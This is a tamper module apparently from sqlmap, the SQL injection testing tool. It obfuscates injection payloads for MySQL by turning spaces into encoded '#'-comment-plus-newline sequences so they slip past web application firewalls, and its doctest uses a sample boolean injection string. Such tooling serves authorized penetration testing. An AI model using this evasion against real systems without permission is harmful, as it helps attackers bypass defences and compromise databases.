#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

from lib.core.common import splitOriginalValue
from lib.core.compat import xrange
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOW

def tamper(payload, **kwargs):
    """
    Replaces space character (' ') with a pound character ('#') followed by a new line ('\n')

    Requirement:
        * MySQL

    Notes:
        * Useful to bypass several web application firewalls
        * The '#' single-line comment used here is MySQL-only (despite this script's legacy name);
          T-SQL has no '#' comment, so it does not apply to Microsoft SQL Server

    >>> tamper('1 AND 9227=9227')
    '1%23%0AAND%23%0A9227=9227'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    retVal = ""

    if payload:
        quote, doublequote, firstspace = False, None, False

        for i in xrange(len(payload)):
            if firstspace and payload[i] == '\'' and not doublequote and (i == 0 or payload[i - 1] != '\\'):
                quote = not quote
            elif firstspace and payload[i] in (doublequote or "\"`[") and not quote and (i == 0 or payload[i - 1] != '\\'):
                doublequote = None if doublequote else payload[i].replace('[', ']')

            if not quote and not doublequote:
                if payload[i].isspace():
                    firstspace = True
                    retVal += "%23%0A"
                elif payload[i] == '#' or payload[i:i + 3] == '-- ':
                    retVal += payload[i:]
                    break
                else:
                    retVal += payload[i]
            else:
                retVal += payload[i]

    return retVal
